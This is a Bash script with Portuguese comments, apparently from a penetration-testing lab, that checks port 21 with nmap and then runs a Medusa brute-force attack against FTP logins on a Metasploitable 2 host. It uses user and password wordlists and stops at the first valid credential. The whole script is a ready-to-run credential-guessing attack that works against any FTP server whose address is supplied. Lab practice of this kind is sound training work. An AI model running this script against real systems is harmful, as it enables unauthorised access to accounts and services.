#!/bin/bash
# ============================================================
# Força bruta em FTP com Medusa
# Alvo: Metasploitable 2 (vsftpd 2.3.4)
# ============================================================
# Uso: ./01_ftp_bruteforce.sh <IP_DO_METASPLOITABLE>

ALVO="$1"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_METASPLOITABLE>"
  exit 1
fi

echo "[*] Verificando se a porta 21 (FTP) está aberta em $ALVO..."
nmap -p 21 -sV "$ALVO"

echo "[*] Iniciando ataque de força bruta via Medusa (FTP)..."
medusa -h "$ALVO" \
       -U ../wordlists/usuarios.txt \
       -P ../wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f

# -h   : host alvo
# -U   : wordlist de usuários
# -P   : wordlists de senhas
# -M   : módulo (serviço) a atacar
# -t 4 : 4 tentativas em paralelo
# -f   : para assim que encontrar a primeira credencial válida
